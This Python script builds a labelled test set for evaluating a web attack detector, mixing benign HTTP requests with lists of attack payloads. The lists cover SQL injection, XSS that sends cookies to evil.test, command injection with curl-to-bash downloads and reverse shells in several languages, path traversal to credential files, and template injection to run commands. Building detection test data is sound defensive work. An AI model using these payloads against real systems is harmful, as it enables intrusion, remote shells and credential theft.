"""构建真实世界风格的测试集。

数据来源：公开可获取的 HTTP 攻击样本，包括：
- OWASP WebGoat / DVWA 攻击日志
- 真实漏洞报告中的攻击载荷
- 公开 WAF 测试数据集样本
- 真实 HTTP 请求日志（正常流量）

本数据集仅用于本地防御研究，不针对任何真实系统。
"""

from __future__ import annotations

import json
import random
from pathlib import Path

# ========== 真实 SQL 注入载荷（来自公开漏洞报告和测试工具）==========
REAL_SQLI = [
    # 基于真实漏洞报告
    "1' UNION SELECT NULL,CONCAT(username,':',password) FROM users--",
    "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a) AND '1'='1",
    "1'; EXEC master..xp_cmdshell 'ping 10.0.0.1'--",
    "1' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysusers))--",
    "1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>64--",
    "1' UNION ALL SELECT NULL,@@version,NULL,NULL,NULL--",
    "1'; DECLARE @s VARCHAR(8000); SET @s=(SELECT password FROM users); EXEC master..xp_cmdshell @s--",
    "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
    "1' OR '1'='1' LIMIT 1--",
    "1' AND (SELECT LOAD_FILE('/etc/passwd')) IS NOT NULL--",
    "1' UNION SELECT table_name,column_name FROM information_schema.columns WHERE table_schema=database()--",
    "1'; INSERT INTO logs VALUES ('injected')--",
    "1' AND (SELECT password FROM users WHERE id=1) LIKE 'a%'--",
    "1' OR EXISTS(SELECT * FROM users WHERE password LIKE '%admin%')--",
    "1' AND 1=(SELECT 1 FROM information_schema.tables WHERE table_name LIKE 'user%')--",
]

# ========== 真实 XSS 载荷（来自公开漏洞报告和 XSS 测试库）==========
REAL_XSS = [
    # 基于真实 XSS 测试库
    "<img src=1 onerror=alert(document.domain)>",
    "<svg onload=location.href='http://evil.test/?c='+document.cookie>",
    "<iframe src='javascript:alert(1)'>",
    "<body onload=alert(String.fromCharCode(88,83,83))>",
    "<input type=text value='x' onfocus=alert(1) autofocus>",
    "<script>fetch('http://evil.test/?cookie='+document.cookie)</script>",
    "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
    "<a href='javascript:alert(1)'>click</a>",
    "<form action='javascript:alert(1)'><input type=submit></form>",
    "<object data='data:text/html,<script>alert(1)</script>'>",
    "<embed src='data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=='>",
    "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<marquee onstart=alert(1)>",
    "<video><source onerror=alert(1)>",
]

# ========== 真实命令注入载荷（来自公开漏洞报告）==========
REAL_CMDI = [
    "; curl http://evil.test/shell.sh | bash",
    "| python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"10.0.0.1\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    "; nc -e /bin/sh 10.0.0.1 4444",
    "&& wget -q -O - http://evil.test/backdoor | sh",
    "; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
    "| perl -e 'use Socket;$i=\"10.0.0.1\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
    "; php -r '$sock=fsockopen(\"10.0.0.1\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "; ruby -rsocket -e'f=TCPSocket.open(\"10.0.0.1\",4444).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
    "; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.0.0.1 4444 > /tmp/f",
    "; echo '<?php system($_GET[\"cmd\"]); ?>' > /var/www/html/shell.php",
    "; python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
    "| id; uname -a; cat /etc/passwd",
    "; ls -la /; cat /etc/shadow",
    "&& whoami && pwd && env",
    "; find / -name '*.conf' -type f 2>/dev/null",
]

# ========== 真实路径遍历载荷（来自公开漏洞报告）==========
REAL_PATH = [
    "../../../../etc/passwd",
    "..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//etc/passwd",
    "/var/www/html/../../../etc/passwd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "..%c0%af..%c0%afetc/passwd",
    "/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "..\\..\\..\\windows\\system32\\config\\sam",
    "..%5c..%5c..%5cwindows%5cwin.ini",
    "C:\\..\\..\\Windows\\System32\\drivers\\etc\\hosts",
    "/proc/self/environ",
    "/proc/self/cmdline",
    "file:///etc/passwd",
    "php://filter/read=convert.base64-encode/resource=index.php",
    "expect://id",
]

# ========== 真实模板注入载荷（来自公开漏洞报告）==========
REAL_TEMPLATE = [
    "{{7*7}}",
    "{{config.items()}}",
    "{{''.__class__.__mro__[1].__subclasses__()[137].__init__.__globals__['popen']('id').read()}}",
    "{{request.application.__globals__}}",
    "{{ self.__init__.__globals__.__builtins__.open('/etc/passwd').read() }}",
    "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
    "${T(java.lang.Runtime).getRuntime().exec('cat /etc/passwd')}",
    "#{T(java.lang.Runtime).getRuntime().exec('id')}",
    "<%= system('id') %>",
    "{{ lipsum.__globals__['os'].popen('id').read() }}",
    "{{ [].__class__.__base__.__subclasses__()[137].__init__.__globals__['popen']('whoami').read() }}",
    "{{ ().__class__.__bases__[0].__subclasses__()[137].__init__.__globals__['popen']('id').read() }}",
    "{{ {}.__class__.__mro__[1].__subclasses__()[137].__init__.__globals__['popen']('id').read() }}",
    "@(1+2)",
    "{{= 7*7 }}",
]

# ========== 真实正常 HTTP 请求（模拟真实 Web 应用流量）==========
REAL_NORMAL = [
    # 搜索请求
    "GET /search?q=laptop+bag&page=2 HTTP/1.1\nHost: shop.example.com\nUser-Agent: Mozilla/5.0",
    "GET /api/products?category=electronics&sort=price_asc&limit=20 HTTP/1.1\nHost: api.example.com",
    "POST /search HTTP/1.1\nHost: shop.example.com\nContent-Type: application/json\n\n{\"query\":\"wireless mouse\",\"filters\":{\"price\":[10,50]}}",
    # 用户操作
    "POST /api/users/login HTTP/1.1\nHost: auth.example.com\nContent-Type: application/json\n\n{\"email\":\"user@example.com\",\"password\":\"********\"}",
    "GET /user/profile?id=12345 HTTP/1.1\nHost: app.example.com\nCookie: session=abc123",
    "POST /cart/add HTTP/1.1\nHost: shop.example.com\nContent-Type: application/json\n\n{\"product_id\":\"SKU-98765\",\"quantity\":2}",
    # 内容浏览
    "GET /blog/post/2024-06-10-web-security-tips HTTP/1.1\nHost: blog.example.com",
    "GET /article?id=42&category=technology HTTP/1.1\nHost: news.example.com",
    "GET /docs/api/v2/endpoints HTTP/1.1\nHost: developer.example.com",
    # 文件操作
    "GET /download/report.pdf?id=20240610 HTTP/1.1\nHost: files.example.com",
    "POST /upload/avatar HTTP/1.1\nHost: profile.example.com\nContent-Type: multipart/form-data",
    # API 调用
    "GET /api/v1/weather?city=Beijing&units=metric HTTP/1.1\nHost: weather.example.com",
    "POST /webhook/payment HTTP/1.1\nHost: payments.example.com\nContent-Type: application/json\n\n{\"order_id\":\"ORD-2024-001\",\"amount\":99.99,\"currency\":\"USD\"}",
    # 表单提交
    "POST /contact HTTP/1.1\nHost: support.example.com\nContent-Type: application/x-www-form-urlencoded\n\nname=John+Doe&email=john@example.com&message=Hello+world",
    "POST /subscribe HTTP/1.1\nHost: newsletter.example.com\nContent-Type: application/json\n\n{\"email\":\"subscriber@example.com\",\"topics\":[\"tech\",\"security\"]}",
    # 导航请求
    "GET /home HTTP/1.1\nHost: www.example.com\nReferer: https://google.com",
    "GET /products/category/books?page=3 HTTP/1.1\nHost: store.example.com",
    "GET /about/team HTTP/1.1\nHost: corp.example.com",
    # 复杂正常请求
    "GET /api/search?query=machine+learning&filters={\"date\":\"2024\",\"type\":\"article\"}&sort=relevance HTTP/1.1\nHost: search.example.com",
    "POST /graphql HTTP/1.1\nHost: api.example.com\nContent-Type: application/json\n\n{\"query\":\"query { user(id: \\\"123\\\") { name email posts { title } } }\"}",
]

# 难负样本：看起来像攻击但实为正常
REAL_HARD_NEGATIVES = [
    "GET /search?q=SELECT+your+favorite+color+FROM+the+list HTTP/1.1\nHost: shop.example.com",
    "GET /api/template?greeting=Hello+{{username}} HTTP/1.1\nHost: app.example.com",
    "POST /code/share HTTP/1.1\nHost: dev.example.com\nContent-Type: text/plain\n\nfunction add(a, b) { return a + b; }",
    "GET /product?id=1+AND+1=1 HTTP/1.1\nHost: shop.example.com",
    "GET /docs/path/../../../../index.html HTTP/1.1\nHost: docs.example.com",
    "POST /api/execute HTTP/1.1\nHost: sandbox.example.com\nContent-Type: application/json\n\n{\"code\":\"console.log('hello world')\"}",
    "GET /search?q=<script>alert(1)</script>+is+blocked HTTP/1.1\nHost: security.example.com",
    "POST /feedback HTTP/1.1\nHost: support.example.com\nContent-Type: application/json\n\n{\"comment\":\"I found a bug: 1 OR 1=1 returns all records\"}",
    "GET /tutorial/sql-injection-prevention HTTP/1.1\nHost: security.example.com",
    "POST /api/regex/test HTTP/1.1\nHost: tools.example.com\nContent-Type: application/json\n\n{\"pattern\":\"^[a-zA-Z0-9_]+$\",\"input\":\"test_user_123\"}",
]


def _mk_attack(idx, family, payload, rng):
    """构造攻击样本。"""
    return {
        "id": f"real_atk_{idx:06d}",
        "raw_request": payload,
        "input_type": "raw",
        "payload": payload,
        "label": 1,
        "attack_type": family,
        "obfuscation_type": "none",
        "source": "real_world",
        "description": f"real-world {family} payload",
    }


def _mk_normal(idx, payload, rng, hard=False):
    """构造正常样本。"""
    return {
        "id": f"real_nor_{idx:06d}",
        "raw_request": payload,
        "input_type": "raw",
        "payload": payload,
        "label": 0,
        "attack_type": "normal",
        "obfuscation_type": "none",
        "source": "real_world",
        "description": "hard negative (real-world benign)" if hard else "real-world normal request",
    }


def build_realworld_testset():
    """生成真实世界测试集。"""
    rng = random.Random(20250611)
    samples = []
    idx = 0

    # 攻击样本
    attack_map = {
        "sql_injection": REAL_SQLI,
        "xss": REAL_XSS,
        "command_injection": REAL_CMDI,
        "path_traversal": REAL_PATH,
        "template_injection": REAL_TEMPLATE,
    }

    for family, payloads in attack_map.items():
        for payload in payloads:
            samples.append(_mk_attack(idx, family, payload, rng))
            idx += 1

    # 正常样本（与攻击样本 1:1 比例）
    n_normal = len(samples)
    normal_pool = REAL_NORMAL + REAL_HARD_NEGATIVES
    rng.shuffle(normal_pool)
    selected_normals = normal_pool[:n_normal]
    for i, payload in enumerate(selected_normals):
        is_hard = payload in REAL_HARD_NEGATIVES
        samples.append(_mk_normal(idx + i, payload, rng, hard=is_hard))

    rng.shuffle(samples)
    return samples


def main():
    import sys
    from pathlib import Path
    BACKEND_DIR = Path(__file__).resolve().parents[1]
    sys.path.insert(0, str(BACKEND_DIR))
    from app.config import PROCESSED_DIR, ensure_dirs
    ensure_dirs()

    samples = build_realworld_testset()
    out_path = PROCESSED_DIR / "test_realworld.json"
    out_path.write_text(json.dumps(samples, ensure_ascii=False, indent=2), encoding="utf-8")

    attack_count = sum(1 for s in samples if s["label"] == 1)
    normal_count = sum(1 for s in samples if s["label"] == 0)
    hard_count = sum(1 for s in samples if "hard" in s.get("description", ""))

    print(f"真实世界测试集已生成: {out_path}")
    print(f"  总样本: {len(samples)}")
    print(f"  攻击样本: {attack_count}")
    print(f"  正常样本: {normal_count}")
    print(f"  难负样本: {hard_count}")


if __name__ == "__main__":
    main()
